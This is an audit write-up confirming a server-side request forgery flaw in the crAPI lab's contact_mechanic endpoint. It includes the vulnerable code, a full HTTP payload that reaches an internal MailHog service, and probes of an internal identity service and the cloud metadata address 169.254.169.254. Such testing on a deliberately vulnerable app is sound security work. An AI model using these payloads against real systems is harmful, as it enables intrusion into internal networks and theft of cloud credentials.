# H16 Independent Audit — SSRF via `mechanic_api`

**Hypothesis:** POST `/workshop/api/merchant/contact_mechanic` uses the client-supplied `mechanic_api` field as the target of `requests.get` with no URL allowlist and returns the response body, enabling SSRF against internal services or arbitrary hosts.

**Auditor method:** Independent re-test from hypothesis statement/class/location only (no verifier evidence).  
**Target:** `http://localhost:8888` (crAPI)  
**Date:** 2026-08-03  
**Verdict:** **audited-confirmed**

---

## Source review (independent)

`targets/crapi/services/workshop/crapi/merchant/views.py` — `ContactMechanicView.post`:

- Requires JWT (`@jwt_auth_required`).
- Serializer only validates presence of `mechanic_api` (string); no host/scheme allowlist.
- Server does:

```python
request_url = request_data["mechanic_api"]
mechanic_response = requests.get(
    request_url,
    params=request_data,
    headers={"Authorization": request.META.get("HTTP_AUTHORIZATION")},
    verify=False,
)
```

- Response body is returned to the client as `response_from_mechanic_api` (JSON if parseable, else raw text).

This is classic request-URL SSRF with full response reflection.

---

## Live reproduction (own payload / success criterion)

### Setup

1. Registered a fresh user: `ssrf_audit_h16_<ts>@example.com`
2. Logged in at `POST /identity/api/auth/login` → Bearer JWT
3. **Success criterion (defined before the request):**  
   If `mechanic_api` is set to an **internal Docker-network service hostname** that is not the intended mechanic report API, the server must still issue the HTTP GET and return distinctive body content from that service in `response_from_mechanic_api`.

### Primary payload (SSRF to internal MailHog)

```http
POST /workshop/api/merchant/contact_mechanic HTTP/1.1
Host: localhost:8888
Authorization: Bearer <user JWT>
Content-Type: application/json

{
  "mechanic_api": "http://mailhog:8025/",
  "mechanic_code": "TRAC_JHN",
  "number_of_repeats": 1,
  "repeat_request_if_failed": false,
  "problem_details": "independent-audit-canary-H16-ZZ9",
  "vin": "AUDITSSRFVIN000001"
}
```

### Observed result

- **HTTP status:** `200 OK`
- **JSON field `status`:** `200`
- **`response_from_mechanic_api`:** full MailHog HTML page (~19KB), including:
  - `<title>MailHog</title>`
  - `ng-app="mailhogApp"`
  - MailHog UI chrome (navbar, search, GitHub link)

That body can only come from the server-side `requests.get` to the Docker-internal hostname `mailhog`, not from a client-side fetch of the public crAPI UI. There is no allowlist preventing this target.

### Supporting observations

1. **Internal identity service** with `mechanic_api=http://crapi-identity:8080/identity/api/v2/user/dashboard` returned TLS negotiation text (`This combination of host and port requires TLS`) in `response_from_mechanic_api` — again proving the workshop process initiated the connection to an attacker-chosen internal host and reflected the response.
2. **Non-routable / link-local** `http://169.254.169.254/latest/meta-data/` caused a gateway timeout (server attempted the outbound request), consistent with unrestricted URL handling (result depends on container network path; not required for confirmation given the MailHog hit).

---

## Judgment

**Confirmed.** Client-controlled `mechanic_api` is used as the full URL for a server-side GET with no host allowlist; the fetched body is returned to the caller. Demonstrated live by retrieving the internal MailHog admin UI (`http://mailhog:8025/`) via `POST /workshop/api/merchant/contact_mechanic`.

**Impact:** SSRF — pivot from the workshop service into the Docker-internal network (MailHog, other service hostnames), with full response body disclosure to any authenticated user.
